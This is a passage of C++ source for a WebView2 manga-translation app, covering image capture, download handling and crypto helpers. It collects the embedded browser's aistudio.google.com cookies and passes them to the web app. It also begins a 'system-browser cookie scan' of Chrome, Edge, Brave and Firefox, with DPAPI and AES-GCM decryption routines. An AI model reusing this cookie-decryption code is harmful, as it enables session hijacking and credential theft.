        L"/avatars/", L"/avatar/", L"/banners/", L"/banner/",
        L"/creatives/", L"/gifs/", L"/decorations/", L"/emojis/",
        L"/smileys/", L"/stickers/", NULL };
    for (int i = 0; junkDirs[i]; i++)
        if (MtHasI(b, junkDirs[i]))
            return TRUE;
    static const wchar_t *adHosts[] = {
        L"pubadx", L"adservice", L"adserver", L"doubleclick", L"adnxs",
        L"propellerads", L"onclck", L"adcash", L"adsterra", L"hilltopads",
        L"clickadu", L"sovrn", L"taboola", L"outbrain", L"zedo",
        L"buysellads", L"sharethrough", L"smartadserver", L"openx",
        L"rubicon", L"criteo", L"pubmatic", L"media.net", NULL };
    for (int i = 0; adHosts[i]; i++)
        if (MtHasI(b, adHosts[i]))
            return TRUE;
    return FALSE;
}

static int MtRecCount(void) {
    std::set<std::wstring> all;
    all.insert(g_recNet.begin(), g_recNet.end());
    all.insert(g_foundStore.begin(), g_foundStore.end());
    return (int)all.size();
}

static void MtFoundAdd(const std::wstring &u) {
    try {
        if (u.empty())
            return;
        if (!g_foundSeen.insert(u).second)
            return;
        g_foundStore.push_back(u);
    } catch (...) {
    }
}

static void MtRecAdd(const std::wstring &u) {
    try {
        if (u.empty())
            return;
        if (!g_recNetSeen.insert(u).second)
            return;
        g_recNet.push_back(u);
    } catch (...) {
    }
}

static void MtResetRecordUi(void);
static BOOL MtIsMangaPlusUrl(const std::wstring &u);
static void MtFillFieldAndClose(const std::vector<std::wstring> &links);
static void MtStartDownload(const std::vector<std::wstring> &urls);
static void MtShowFolderOverlay(void);
static void MtOnExtractBtn(void);
static void MtShowExtractMenu(void);
static void LayoutApp(void);
static void LayoutBrowser(void);
static void MtCloseExtractMenu(void);
static void MtFireUploadBatch(void);
static void Wv2Recount(void);
static void MtOpenBrowserUi(void);
static void MtOpenBrowserUrl(const std::wstring &url);
static void MtShowBrowser(void);
static BOOL MtGlobeAllowed(void);

#if defined(_MSC_VER)
#define MT_HAS_SEH 1
#else
#define MT_HAS_SEH 0
#endif

template <typename IFACE>
struct MtHandlerBase : public IFACE {
    volatile LONG m_ref;
    MtHandlerBase() : m_ref(1) {}
    virtual HRESULT STDMETHODCALLTYPE QueryInterface(REFIID riid, void **ppv) {
        if (ppv == NULL)
            return E_POINTER;
#if defined(_MSC_VER)
        if (riid == IID_IUnknown || riid == __uuidof(IFACE)) {
            *ppv = static_cast<IFACE *>(this);
            InterlockedIncrement(&m_ref);
            return S_OK;
        }
        *ppv = NULL;
        return E_NOINTERFACE;
#else
        *ppv = static_cast<IFACE *>(this);
        InterlockedIncrement(&m_ref);
        return S_OK;
#endif
    }
    virtual ULONG STDMETHODCALLTYPE AddRef() {
        return (ULONG)InterlockedIncrement(&m_ref);
    }
    virtual ULONG STDMETHODCALLTYPE Release() {
        return (ULONG)InterlockedDecrement(&m_ref);
    }
};

struct MtExecHandler : MtHandlerBase<ICoreWebView2ExecuteScriptCompletedHandler> {
    int mode;
    explicit MtExecHandler(int m) : mode(m) {}
    virtual HRESULT STDMETHODCALLTYPE Invoke(HRESULT errorCode,
                                             LPCWSTR resultObjectAsJson) {
#if MT_HAS_SEH
        __try {
            return MtExecImpl(mode, errorCode, resultObjectAsJson);
        } __except (MtSehLog("exec", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return MtExecImpl(mode, errorCode, resultObjectAsJson);
#endif
    }
    static HRESULT MtExecImpl(int mode, HRESULT errorCode,
                              LPCWSTR resultObjectAsJson);
};

static MtExecHandler g_execExtract(0);
static MtExecHandler g_execCount(2);
static MtExecHandler g_execGetUrl(3);
static MtExecHandler g_execFill(4);
static MtExecHandler g_execReaderWatch(5);
static MtExecHandler g_execDlList(9);
static MtExecHandler g_execDlStep(10);
static MtExecHandler g_execDlStepB(13);
static MtExecHandler g_execDlStepC(14);
static MtExecHandler g_execUpPoll(12);
static MtExecHandler g_execNoop(11);
static MtExecHandler g_execCollectStore(15);

struct MtNoopScriptHandler
        : MtHandlerBase<
            ICoreWebView2AddScriptToExecuteOnDocumentCreatedCompletedHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(HRESULT errorCode, LPCWSTR id) {
#if MT_HAS_SEH
        __try {
            return NoopImpl(errorCode, id);
        } __except (MtSehLog("noopScript", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return NoopImpl(errorCode, id);
#endif
    }
    static HRESULT NoopImpl(HRESULT errorCode, LPCWSTR id) {
        (void)errorCode; (void)id;
        return S_OK;
    }
};
static MtNoopScriptHandler g_noopScript;

static void MtSetStatusCount(int n) {
    std::wstring s;
    if (n > 0) {
        s = std::to_wstring(n);
        s += L" \u0639\u06A9\u0633 \u0622\u0645\u0627\u062F\u0647";
    } else {
        s = L"\u2014";
    }
    SetWindowTextW(g_lblStatus, s.c_str());
}

struct MtNavStartHandler : MtHandlerBase<ICoreWebView2NavigationStartingEventHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(ICoreWebView2 *sender,
                                             ICoreWebView2NavigationStartingEventArgs *args) {
#if MT_HAS_SEH
        __try {
            return NavStartImpl(sender, args);
        } __except (MtSehLog("navStart", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return NavStartImpl(sender, args);
#endif
    }
    static HRESULT NavStartImpl(ICoreWebView2 *sender,
                                ICoreWebView2NavigationStartingEventArgs *args);
};

struct MtNavDoneHandler : MtHandlerBase<ICoreWebView2NavigationCompletedEventHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(ICoreWebView2 *sender,
                                             ICoreWebView2NavigationCompletedEventArgs *args) {
#if MT_HAS_SEH
        __try {
            return NavDoneImpl(sender, args);
        } __except (MtSehLog("navDone", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return NavDoneImpl(sender, args);
#endif
    }
    static HRESULT NavDoneImpl(ICoreWebView2 *sender,
                               ICoreWebView2NavigationCompletedEventArgs *args);
};

struct MtSrcChangedHandler : MtHandlerBase<ICoreWebView2SourceChangedEventHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(ICoreWebView2 *sender,
                                             ICoreWebView2SourceChangedEventArgs *args) {
#if MT_HAS_SEH
        __try {
            return SrcChangedImpl(sender, args);
        } __except (MtSehLog("srcChanged", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return SrcChangedImpl(sender, args);
#endif
    }
    static HRESULT SrcChangedImpl(ICoreWebView2 *sender,
                                  ICoreWebView2SourceChangedEventArgs *args);
};

static MtNavStartHandler g_navStartHandler;
static MtNavDoneHandler g_navDoneHandler;
static MtSrcChangedHandler g_srcHandler;

struct MtResReqHandler
        : MtHandlerBase<ICoreWebView2WebResourceRequestedEventHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(
            ICoreWebView2 *sender,
            ICoreWebView2WebResourceRequestedEventArgs *args) {
#if MT_HAS_SEH
        __try {
            return Impl(sender, args);
        } __except (MtSehLog("resReq", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return Impl(sender, args);
#endif
    }
    static HRESULT Impl(ICoreWebView2 *sender,
                        ICoreWebView2WebResourceRequestedEventArgs *args);
};

struct MtMsgHandler
        : MtHandlerBase<ICoreWebView2WebMessageReceivedEventHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(
            ICoreWebView2 *sender,
            ICoreWebView2WebMessageReceivedEventArgs *args) {
#if MT_HAS_SEH
        __try {
            return Impl(sender, args);
        } __except (MtSehLog("webMsg", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return Impl(sender, args);
#endif
    }
    static HRESULT Impl(ICoreWebView2 *sender,
                        ICoreWebView2WebMessageReceivedEventArgs *args);
};

struct MtAisCookieHandler
        : MtHandlerBase<ICoreWebView2GetCookiesCompletedHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(
            HRESULT errorCode,
            ICoreWebView2CookieList *cookieCollection) {
#if MT_HAS_SEH
        __try {
            return Impl(errorCode, cookieCollection);
        } __except (MtSehLog("aisCookies", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return Impl(errorCode, cookieCollection);
#endif
    }
    static HRESULT Impl(HRESULT errorCode,
                        ICoreWebView2CookieList *cookieCollection);
};

struct MtAisMsgHandler
        : MtHandlerBase<ICoreWebView2WebMessageReceivedEventHandler> {
    virtual HRESULT STDMETHODCALLTYPE Invoke(
            ICoreWebView2 *sender,
            ICoreWebView2WebMessageReceivedEventArgs *args) {
#if MT_HAS_SEH
        __try {
            return Impl(sender, args);
        } __except (MtSehLog("aisMsg", GetExceptionInformation())) {
            return S_OK;
        }
#else
        return Impl(sender, args);
#endif
    }
    static HRESULT Impl(ICoreWebView2 *sender,
                        ICoreWebView2WebMessageReceivedEventArgs *args);
};

static MtResReqHandler g_resReqHandler;
static MtMsgHandler g_msgHandler;
static EventRegistrationToken g_evTokResReq;
static EventRegistrationToken g_evTokMsg;
static MtAisCookieHandler g_aisCookieHandler;
static MtAisMsgHandler g_aisMsgHandler;
static EventRegistrationToken g_evTokAisMsg;

HRESULT MtResReqHandler::Impl(
        ICoreWebView2 *sender,
        ICoreWebView2WebResourceRequestedEventArgs *args) {
    (void)sender;
    if (!g_recording || args == NULL)
        return S_OK;
    try {
        ICoreWebView2WebResourceRequest *req = NULL;
        if (FAILED(args->get_Request(&req)) || req == NULL)
            return S_OK;
        LPWSTR uri = NULL;
        BOOL img = FALSE;
        if (SUCCEEDED(req->get_Uri(&uri)) && uri != NULL) {
            std::wstring u(uri);
            CoTaskMemFree(uri);
            std::wstring b = MtUrlBase(u);
            if (MtEndsWithI(b, L".jpg") || MtEndsWithI(b, L".jpeg")
                    || MtEndsWithI(b, L".png") || MtEndsWithI(b, L".webp")
                    || MtEndsWithI(b, L".avif") || MtEndsWithI(b, L".bmp")
                    || MtEndsWithI(b, L".tiff") || MtEndsWithI(b, L".tif"))
                img = TRUE;
            if (!img) {
                ICoreWebView2HttpRequestHeaders *hdrs = NULL;
                if (SUCCEEDED(req->get_Headers(&hdrs)) && hdrs != NULL) {
                    LPWSTR v = NULL;
                    if (SUCCEEDED(hdrs->GetHeader(L"sec-fetch-dest", &v))
                            && v != NULL) {
                        if (_wcsicmp(v, L"image") == 0)
                            img = TRUE;
                        CoTaskMemFree(v);
                    }
                    if (!img) {
                        LPWSTR acc = NULL;
                        if (SUCCEEDED(hdrs->GetHeader(L"accept", &acc))
                                && acc != NULL) {
                            std::wstring a(acc);
                            CoTaskMemFree(acc);
                            for (size_t i = 0; i < a.size(); i++) {
                                wchar_t c = a[i];
                                if (c >= L'A' && c <= L'Z')
                                    a[i] = c - L'A' + L'a';
                            }
                            if (a.find(L"image/") != std::wstring::npos
                                    && a.find(L"text/html")
                                       == std::wstring::npos)
                                img = TRUE;
                        }
                    }
                    hdrs->Release();
                }
            }
            if (!img) {
                std::wstring f = u;
                size_t h = f.find(L'#');
                if (h != std::wstring::npos)
                    f = f.substr(0, h);
                if (MtEndsWithI(f, L".jpg") || MtEndsWithI(f, L".jpeg")
                        || MtEndsWithI(f, L".png") || MtEndsWithI(f, L".webp")
                        || MtEndsWithI(f, L".avif") || MtEndsWithI(f, L".bmp")
                        || MtEndsWithI(f, L".tiff") || MtEndsWithI(f, L".tif"))
                    img = TRUE;
            }
            if (img && !MtJunkUrl(u))
                MtRecAdd(u);
        }
        req->Release();
    } catch (...) {
    }
    return S_OK;
}

static void MtOnDlItem(int idx, int slot, const std::wstring &d) {
    if (idx >= 0 && idx < (int)g_dlData.size()) {
        if (d.size() > 32 && d.compare(0, 5, L"data:") == 0) {
            g_dlData[idx] = d;
            g_dlOk++;
        } else {
            g_dlBad++;
        }
        g_dlDone++;
    }
    wchar_t sb[64];
    swprintf(sb, 64, L"\u2B07 %d/%d", g_dlDone, (int)g_dlUrls.size());
    if (g_lblStatus != NULL)
        SetWindowTextW(g_lblStatus, sb);
    if (g_dlNext < g_dlUrls.size()) {
        PostMessage(g_hwnd, WM_APP_DL_STEP, (WPARAM)slot, 0);
        return;
    }
    if ((size_t)g_dlDone < g_dlUrls.size())
        return;
    if (g_dlOk > 0 && g_webApp != NULL) {
        PostMessage(g_hwnd, WM_APP_UP_START, 0, 0);
    } else {
        PostMessage(g_hwnd, WM_APP_DL_FAIL, 0, 0);
    }
}

HRESULT MtMsgHandler::Impl(
        ICoreWebView2 *sender,
        ICoreWebView2WebMessageReceivedEventArgs *args) {
    (void)sender;
    try {
        if (args == NULL)
            return S_OK;
        LPWSTR msg = NULL;
        if (FAILED(args->TryGetWebMessageAsString(&msg))
                || msg == NULL)
            return S_OK;
        std::vector<std::wstring> links;
        std::wstring m(msg);
        CoTaskMemFree(msg);
        if (m.compare(0, 6, L"MTIMG ") == 0) {
            std::wstring u = m.size() > 6 ? m.substr(6) : L"";
            if (g_recording && !u.empty() && !MtJunkUrl(u))
                MtRecAdd(u);
            return S_OK;
        }
        if (m.compare(0, 6, L"MTDLC ") == 0) {
            const wchar_t *p = m.c_str() + 6;
            wchar_t *e1 = NULL, *e2 = NULL, *e3 = NULL, *e4 = NULL;
            int idx = (int)wcstol(p, &e1, 10);
            int slot = (e1 && *e1 == L' ') ? (int)wcstol(e1 + 1, &e2, 10) : -1;
            int seq = (e2 && *e2 == L' ') ? (int)wcstol(e2 + 1, &e3, 10) : -1;
            int total = (e3 && *e3 == L' ') ? (int)wcstol(e3 + 1, &e4, 10) : 0;
            if (e4 && *e4 == L' ' && seq >= 0 && total > 0) {
                std::wstring chunk(e4 + 1);
                if (seq == 0)
                    g_dlChunkBuf[idx] = chunk;
                else
                    g_dlChunkBuf[idx] += chunk;
                if (seq >= total - 1) {
                    std::wstring full = g_dlChunkBuf[idx];
                    g_dlChunkBuf.erase(idx);
                    MtOnDlItem(idx, slot, full);
                }
            }
            return S_OK;
        }
        if (m.compare(0, 5, L"MTDL ") == 0) {
            const wchar_t *p = m.c_str() + 5;
            wchar_t *e1 = NULL, *e2 = NULL;
            int idx = (int)wcstol(p, &e1, 10);
            int slot = (e1 && *e1 == L' ') ? (int)wcstol(e1 + 1, &e2, 10) : -1;
            std::wstring d = (e2 && *e2 == L' ')
                ? std::wstring(e2 + 1) : std::wstring();
            MtOnDlItem(idx, slot, d);
            return S_OK;
        }
        if (m.compare(0, 10, L"MTCHAPTER ") == 0) {
            if (m.size() > 70000 || !MtParseMaybeWrapped(m.c_str()+10, links)
                || links.empty() || links.size() > 30) return S_OK;
            for (const auto &link : links)
                if ((link.compare(0,8,L"https://") && link.compare(0,7,L"http://"))
                    || link.size()>2048 || link.find_first_of(L"\r\n\t ") != std::wstring::npos)
                    return S_OK;
            if (MessageBoxW(g_hwndBr, L"Send selected chapter links to Manga Translator?",
                            L"Manga Cloud", MB_OKCANCEL | MB_ICONQUESTION) == IDOK)
                MtFillFieldAndClose(links);
            return S_OK;
        }
        MtParseMaybeWrapped(m.c_str(), links);
        if (links.empty())
            return S_OK;
        g_selUrls = links;
        MtLog("webMsg: folder selection received");
        PostMessage(g_hwnd, WM_APP_MENU_SHOW, 0, 0);
    } catch (...) {
    }
    return S_OK;
}

static std::string MtUtf8FromWide(const std::wstring &s) {
    std::string out;
    try {
        if (s.empty())
            return out;
        int need = WideCharToMultiByte(CP_UTF8, 0, s.c_str(),
                                       (int)s.size(), NULL, 0, NULL, FALSE);
        if (need <= 0)
            return out;
        std::vector<char> buf((size_t)need + 1, 0);
        int done = WideCharToMultiByte(CP_UTF8, 0, s.c_str(),
                                       (int)s.size(), &buf[0], need,
                                       NULL, FALSE);
        if (done <= 0)
            return out;
        out.assign(&buf[0], (size_t)done);
    } catch (...) {
        return std::string();
    }
    return out;
}

static std::string MtBase64(const std::string &in) {
    static const char *tbl =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
        "abcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    try {
        size_t n = in.size();
        out.reserve(((n + 2) / 3) * 4);
        size_t i = 0;
        for (; i + 3 <= n; i += 3) {
            unsigned v = (unsigned char)in[i];
            v = (v << 8) | (unsigned char)in[i + 1];
            v = (v << 8) | (unsigned char)in[i + 2];
            out += tbl[(v >> 18) & 63];
            out += tbl[(v >> 12) & 63];
            out += tbl[(v >> 6) & 63];
            out += tbl[v & 63];
        }
        if (i + 1 == n) {
            unsigned v = (unsigned char)in[i];
            out += tbl[(v >> 2) & 63];
            out += tbl[(v << 4) & 63];
            out += '=';
            out += '=';
        } else if (i + 2 == n) {
            unsigned v = (unsigned char)in[i];
            v = (v << 8) | (unsigned char)in[i + 1];
            out += tbl[(v >> 10) & 63];
            out += tbl[(v >> 4) & 63];
            out += tbl[(v << 2) & 63];
            out += '=';
        }
    } catch (...) {
        return std::string();
    }
    return out;
}

static void MtAisCloudReply(const std::wstring &b64) {
    try {
        if (g_webApp == NULL)
            return;
        std::wstring js;
        if (b64.empty()) {
            js = L"window.__mangaAisCloudReply&&"
                 L"window.__mangaAisCloudReply('');";
        } else {
            js = L"window.__mtAisB64='" + b64 + L"';"
                 L"window.__mangaAisCloudReply&&"
                 L"window.__mangaAisCloudReply('" + b64 + L"');";
        }
        g_webApp->ExecuteScript(js.c_str(), &g_execNoop);
    } catch (...) {
    }
}

static void MtAisSendCookies(void) {
    try {
        if (g_webApp == NULL)
            return;
        ICoreWebView2_2 *wv2 = NULL;
        HRESULT hrQ = g_webApp->QueryInterface(__uuidof(ICoreWebView2_2),
                                               (void **)&wv2);
        if (FAILED(hrQ) || wv2 == NULL) {
            char lb[96];
            sprintf(lb, "ais: no cookie manager hr=%08lX",
                    (unsigned long)hrQ);
            MtLog(lb);
            MtAisCloudReply(L"");
            return;
        }
        ICoreWebView2CookieManager *cm = NULL;
        HRESULT hr = wv2->get_CookieManager(&cm);
        wv2->Release();
        if (FAILED(hr) || cm == NULL) {
            char lb[96];
            sprintf(lb, "ais: no cookie manager hr=%08lX",
                    (unsigned long)hr);
            MtLog(lb);
            MtAisCloudReply(L"");
            return;
        }
        hr = cm->GetCookies(L"https://aistudio.google.com",
                            &g_aisCookieHandler);
        if (FAILED(hr)) {
            char lb[96];
            sprintf(lb, "ais: GetCookies failed hr=%08lX",
                    (unsigned long)hr);
            MtLog(lb);
            cm->Release();
            MtAisCloudReply(L"");
            return;
        }
        MtLog("ais: GetCookies dispatched");
        cm->Release();
    } catch (...) {
        MtAisCloudReply(L"");
    }
}

static void MtAisOpenLogin(void) {
    try {
        if (g_webBr != NULL) {
            MtShowBrowser();
            g_webBr->Navigate(MT_AIS_URL);
            return;
        }
        g_aisLoginPending = TRUE;
        MtOpenBrowserUi();
    } catch (...) {
    }
}

/* ---- system-browser cookie scan (Chrome/Edge/Brave/Chromium + Firefox) ---- */

struct sqlite3;
struct sqlite3_stmt;
typedef int (*PFN_sqlite3_open)(const char *, sqlite3 **);
typedef int (*PFN_sqlite3_prepare_v2)(sqlite3 *, const char *, int,
                                      sqlite3_stmt **, const char **);
typedef int (*PFN_sqlite3_step)(sqlite3_stmt *);
typedef const unsigned char *(*PFN_sqlite3_column_text)(
        sqlite3_stmt *, int);
typedef const void *(*PFN_sqlite3_column_blob)(sqlite3_stmt *, int);
typedef int (*PFN_sqlite3_column_bytes)(sqlite3_stmt *, int);
typedef int (*PFN_sqlite3_finalize)(sqlite3_stmt *);
typedef int (*PFN_sqlite3_close)(sqlite3 *);

#define MT_SQLITE_OK  0
#define MT_SQLITE_ROW 100

struct MtSqlite {
    HMODULE mod;
    PFN_sqlite3_open open;
    PFN_sqlite3_prepare_v2 prepare;
    PFN_sqlite3_step step;
    PFN_sqlite3_column_text coltext;
    PFN_sqlite3_column_blob colblob;
    PFN_sqlite3_column_bytes colbytes;
    PFN_sqlite3_finalize finalize;
    PFN_sqlite3_close close;
};

static BOOL MtSqliteLoad(MtSqlite *s)
{
    ZeroMemory(s, sizeof(*s));
    s->mod = LoadLibraryW(L"winsqlite3.dll");
    if (s->mod == NULL)
        return FALSE;
    s->open = (PFN_sqlite3_open)(void *)GetProcAddress(
            s->mod, "sqlite3_open");
    s->prepare = (PFN_sqlite3_prepare_v2)(void *)GetProcAddress(
            s->mod, "sqlite3_prepare_v2");
    s->step = (PFN_sqlite3_step)(void *)GetProcAddress(
            s->mod, "sqlite3_step");
    s->coltext = (PFN_sqlite3_column_text)(void *)GetProcAddress(
            s->mod, "sqlite3_column_text");
    s->colblob = (PFN_sqlite3_column_blob)(void *)GetProcAddress(
            s->mod, "sqlite3_column_blob");
    s->colbytes = (PFN_sqlite3_column_bytes)(void *)GetProcAddress(
            s->mod, "sqlite3_column_bytes");
    s->finalize = (PFN_sqlite3_finalize)(void *)GetProcAddress(
            s->mod, "sqlite3_finalize");
    s->close = (PFN_sqlite3_close)(void *)GetProcAddress(
            s->mod, "sqlite3_close");
    if (!s->open || !s->prepare || !s->step || !s->coltext || !s->colblob
            || !s->colbytes || !s->finalize || !s->close) {
        FreeLibrary(s->mod);
        ZeroMemory(s, sizeof(*s));
        return FALSE;
    }
    return TRUE;
}

static std::string MtReadFileW(const std::wstring &path)
{
    std::string out;
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE)
        return out;
    char buf[8192];
    DWORD rd = 0;
    for (;;) {
        if (!ReadFile(h, buf, sizeof(buf), &rd, NULL) || rd == 0)
            break;
        out.append(buf, (size_t)rd);
        if (out.size() > (size_t)32 * 1024 * 1024)
            break;
    }
    CloseHandle(h);
    return out;
}

static BOOL MtB64Dec(const std::string &in, std::vector<unsigned char> &out)
{
    static const char *tbl =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
        "abcdefghijklmnopqrstuvwxyz0123456789+/";
    int bits = 0;
    unsigned acc = 0;
    out.clear();
    for (size_t i = 0; i < in.size(); i++) {
        char c = in[i];
        const char *q = NULL;
        if (c == '=' || c == '\r' || c == '\n' || c == ' ')
            continue;
        q = strchr(tbl, c);
        if (!q)
            return FALSE;
        acc = (acc << 6) | (unsigned)(q - tbl);
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out.push_back((unsigned char)((acc >> bits) & 0xFF));
        }
    }
    return out.size() > 0;
}

static std::string MtJsonStr(const std::string &text, const char *key,
                             size_t from)
{
    std::string pat = "\"";
    pat += key;
    pat += "\"";
    size_t p = text.find(pat, from);
    if (p == std::string::npos)
        return "";
    p = text.find(':', p + pat.size());
    if (p == std::string::npos)
        return "";
    p = text.find('"', p);
    if (p == std::string::npos)
        return "";
    p++;
    std::string out;
    while (p < text.size()) {
        char c = text[p];
        if (c == '"')
            break;
        if (c == '\\' && p + 1 < text.size())
            p++;
        out += text[p];
        p++;
    }
    return out;
}

static BOOL MtDpapi(const std::vector<unsigned char> &blob,
                    std::vector<unsigned char> &out)
{
    DATA_BLOB inb, outb;
    ZeroMemory(&inb, sizeof(inb));
    ZeroMemory(&outb, sizeof(outb));
    inb.pbData = (BYTE *)blob.data();
    inb.cbData = (DWORD)blob.size();
    if (!CryptUnprotectData(&inb, NULL, NULL, NULL, NULL, 0, &outb))
        return FALSE;
    out.assign(outb.pbData, outb.pbData + outb.cbData);
    LocalFree(outb.pbData);
    return TRUE;
}

static BOOL MtAesGcmLen(const unsigned char *key, ULONG keyLen,
                        const unsigned char *nonce,
                        const unsigned char *ct, int ctLen,
                        const unsigned char *tag, std::string &out)
{
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE kh = NULL;
    BOOL ok = FALSE;
    NTSTATUS st;
    st = BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (BCRYPT_SUCCESS(st)) {
        st = BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                               (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                               sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
        if (BCRYPT_SUCCESS(st)) {
            st = BCryptGenerateSymmetricKey(alg, &kh, NULL, 0,
                                            (PUCHAR)key, keyLen, 0);
            if (BCRYPT_SUCCESS(st)) {
                BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
                BCRYPT_INIT_AUTH_MODE_INFO(ai);
                ai.pbNonce = (PUCHAR)nonce;
                ai.cbNonce = 12;
                ai.pbTag = (PUCHAR)tag;
                ai.cbTag = 16;
                std::vector<unsigned char> buf(
                        (size_t)(ctLen > 0 ? ctLen : 1) + 16, 0);
                ULONG outLen = 0;
                st = BCryptDecrypt(kh, (PUCHAR)ct, (ULONG)ctLen, &ai,
                                   NULL, 0, &buf[0], (ULONG)buf.size(),
                                   &outLen, 0);
                if (BCRYPT_SUCCESS(st) && outLen > 0) {
                    out.assign((const char *)&buf[0], (size_t)outLen);
                    ok = TRUE;
                }
                BCryptDestroyKey(kh);
            }
        }
        BCryptCloseAlgorithmProvider(alg, 0);
    }
    return ok;
}

static BOOL MtAesGcm(const unsigned char *key, const unsigned char *nonce,
                     const unsigned char *ct, int ctLen,
                     const unsigned char *tag, std::string &out)
{
    return MtAesGcmLen(key, 32, nonce, ct, ctLen, tag, out);
}

static BOOL MtSha256(const unsigned char *data, ULONG len, unsigned char out[32])
{
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_HASH_HANDLE hh = NULL;
    BOOL ok = FALSE;
    if (BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(
            &alg, BCRYPT_SHA256_ALGORITHM, NULL, 0))) {
        if (BCRYPT_SUCCESS(BCryptCreateHash(alg, &hh, NULL, 0, NULL, 0, 0))) {
            if (BCRYPT_SUCCESS(BCryptHashData(hh, (PUCHAR)data, len, 0))
                    && BCRYPT_SUCCESS(BCryptFinishHash(hh, out, 32, 0)))
                ok = TRUE;
            BCryptDestroyHash(hh);
        }
        BCryptCloseAlgorithmProvider(alg, 0);
    }
    return ok;
}

static BOOL MtHmacSha256(const unsigned char *key, ULONG klen,
                         const unsigned char *data, ULONG dlen,
                         unsigned char out[32])
{
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_HASH_HANDLE hh = NULL;
    BOOL ok = FALSE;
    if (BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(
            &alg, BCRYPT_SHA256_ALGORITHM, NULL, BCRYPT_ALG_HANDLE_HMAC_FLAG))) {
        if (BCRYPT_SUCCESS(BCryptCreateHash(
                alg, &hh, NULL, 0, (PUCHAR)key, klen, 0))) {
            if (BCRYPT_SUCCESS(BCryptHashData(hh, (PUCHAR)data, dlen, 0))
                    && BCRYPT_SUCCESS(BCryptFinishHash(hh, out, 32, 0)))
                ok = TRUE;
            BCryptDestroyHash(hh);
        }
        BCryptCloseAlgorithmProvider(alg, 0);
    }
    return ok;
}

static BOOL MtCopyFileShareW(const std::wstring &src, const std::wstring &dst)
{
    if (CopyFileW(src.c_str(), dst.c_str(), FALSE))
        return TRUE;
    HANDLE hs = CreateFileW(
        src.c_str(), GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_EXISTING, FILE_FLAG_SEQUENTIAL_SCAN, NULL);
    if (hs == INVALID_HANDLE_VALUE)
        return FALSE;
    HANDLE hd = CreateFileW(
        dst.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL, NULL);
    if (hd == INVALID_HANDLE_VALUE) {
        CloseHandle(hs);
        return FALSE;
    }
    BOOL ok = TRUE;
    unsigned char buf[65536];
    DWORD rd = 0, wr = 0;
    while (ReadFile(hs, buf, sizeof(buf), &rd, NULL) && rd > 0) {
        if (!WriteFile(hd, buf, rd, &wr, NULL) || wr != rd) {
            ok = FALSE;
            break;
        }
    }
    CloseHandle(hd);
    CloseHandle(hs);
    return ok;
}

static std::string MtB64UrlEnc(const unsigned char *data, size_t len)
{
    std::string b64 = MtBase64(std::string((const char *)data, len));
    for (size_t i = 0; i < b64.size(); i++) {
        if (b64[i] == '+') b64[i] = '-';
        else if (b64[i] == '/') b64[i] = '_';
    }
    while (!b64.empty() && b64.back() == '=')
        b64.pop_back();
    return b64;
}

static BOOL MtB64UrlDec(const std::string &in, std::vector<unsigned char> &out)
{
    std::string s = in;
    for (size_t i = 0; i < s.size(); i++) {
        if (s[i] == '-') s[i] = '+';
        else if (s[i] == '_') s[i] = '/';
    }
    while (s.size() % 4 != 0)
        s += '=';
    return MtB64Dec(s, out);
}

static std::string MtJsonEsc(const std::string &s)
{
    std::string out;
    out.reserve(s.size() + 8);
    for (size_t i = 0; i < s.size(); i++) {
        unsigned char c = (unsigned char)s[i];
        if (c == '"') out += "\\\"";
        else if (c == '\\') out += "\\\\";
        else if (c == '\b') out += "\\b";
        else if (c == '\f') out += "\\f";
        else if (c == '\n') out += "\\n";
        else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t";
        else if (c < 0x20) {
            char tmp[8];
            sprintf(tmp, "\\u%04x", (unsigned)c);
            out += tmp;
        } else {
            out += (char)c;
        }
    }
    return out;
}

/* Portable RFC 7748 X25519 (TweetNaCl field arithmetic) */
typedef int64_t MtGf[16];
static void MtGfCar(MtGf o)
{
    for (int i = 0; i < 16; i++) {
        o[i] += (1LL << 16);
        int64_t c = o[i] >> 16;
        o[(i + 1) * (i < 15)] += c - 1 + 37 * (c - 1) * (i == 15);
        o[i] -= c << 16;
    }
}
static void MtGfSel(MtGf p, MtGf q, int b)
{
    int64_t t, c = ~(b - 1);
    for (int i = 0; i < 16; i++) {
        t = c & (p[i] ^ q[i]);
        p[i] ^= t;
        q[i] ^= t;
    }
}
static void MtGfAdd(MtGf o, const MtGf a, const MtGf b)
{
    for (int i = 0; i < 16; i++) o[i] = a[i] + b[i];
}
static void MtGfSub(MtGf o, const MtGf a, const MtGf b)
{
